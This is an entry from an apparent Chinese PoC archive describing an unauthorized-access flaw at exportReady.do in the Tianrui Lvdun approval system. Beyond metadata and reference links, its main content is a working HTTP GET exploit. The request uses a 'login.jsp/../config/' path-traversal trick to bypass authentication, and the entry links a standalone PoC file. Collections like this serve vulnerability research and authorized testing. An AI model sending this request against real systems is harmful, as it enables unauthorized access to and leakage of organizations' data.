---
title: 天锐绿盾审批系统 exportReady.do 未授权访问漏洞
cve: ''
severity: 高危
type: 不正确的访问控制
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-11-06'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1986272072774586368
biupoc_url: https://poc.biu.life/ti/AXEuVY50e1GR3UyU43A5Q3_qY-wT3mBSs1Gw91aH8fwxg6BkktnWljkXxtmNNP0z75u6yqrGpSEWS281YpTHX5cbNkcauUPCCuS4Z8zEO6CE3C5aD54oxw
references:
- https://mrxn.net/jswz/trwfe-exportReady-data-leak.html
- https://www.ddpoc.com/DVB-2025-10327.html
- https://cn-sec.com/archives/4652194.html
- https://mrxn.net/page/10
- https://buaq.net/go-374094.html
---

# 天锐绿盾审批系统 exportReady.do 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AXEuVY50e1GR3UyU43A5Q3_qY-wT3mBSs1Gw91aH8fwxg6BkktnWljkXxtmNNP0z75u6yqrGpSEWS281YpTHX5cbNkcauUPCCuS4Z8zEO6CE3C5aD54oxw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：不正确的访问控制
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-11-06
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 exportReady.do 未授权访问漏洞

## PoC

```http
GET /trwfe/login.jsp/../config/exportReady.do HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-exportready-do-未授权访问漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-exportready-do-未授权访问漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1986272072774586368
- https://mrxn.net/jswz/trwfe-exportReady-data-leak.html
- https://www.ddpoc.com/DVB-2025-10327.html
- https://cn-sec.com/archives/4652194.html
- https://mrxn.net/page/10
- https://buaq.net/go-374094.html
